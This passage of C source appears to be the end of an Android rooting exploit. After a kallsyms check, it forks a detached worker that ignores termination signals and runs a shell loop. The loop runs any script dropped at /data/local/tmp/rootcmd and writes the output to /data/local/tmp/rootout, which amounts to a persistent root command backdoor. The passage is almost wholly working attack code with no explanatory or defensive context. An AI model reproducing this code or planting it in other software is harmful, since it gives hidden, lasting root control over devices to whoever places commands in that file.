        printf("kallsyms open failed errno=%d\n", errno);
    }
    pid_t worker = fork();
    if (worker == 0) {
        close(fd);
        if (backing >= 0)
            close(backing);
        setsid();
        int nullfd = open("/dev/null", O_RDWR);
        if (nullfd >= 0) {
            dup2(nullfd, 0);
            dup2(nullfd, 1);
            dup2(nullfd, 2);
            if (nullfd > 2)
                close(nullfd);
        }
        static const char loop[] =
            "umask 022\n"
            "trap '' HUP TERM INT\n"
            "{ echo READY; id; } > /data/local/tmp/rootready 2>&1\n"
            "while true; do\n"
            " if [ -f /data/local/tmp/rootcmd ]; then\n"
            "  mv /data/local/tmp/rootcmd /data/local/tmp/rootcmd.run 2>/dev/null\n"
            "  { id; /system/bin/sh /data/local/tmp/rootcmd.run; echo __RC=$?__; } > /data/local/tmp/rootout 2>&1\n"
            "  rm -f /data/local/tmp/rootcmd.run\n"
            " fi\n"
            " sleep 1\n"
            "done\n";
        execl("/system/bin/sh", "sh", "-c", loop, (char *)0);
        _exit(127);
    }
    printf("root worker pid=%d\n", (int)worker);
    usleep(300000);
    return getuid() == 0 ? 0 : 1;
}
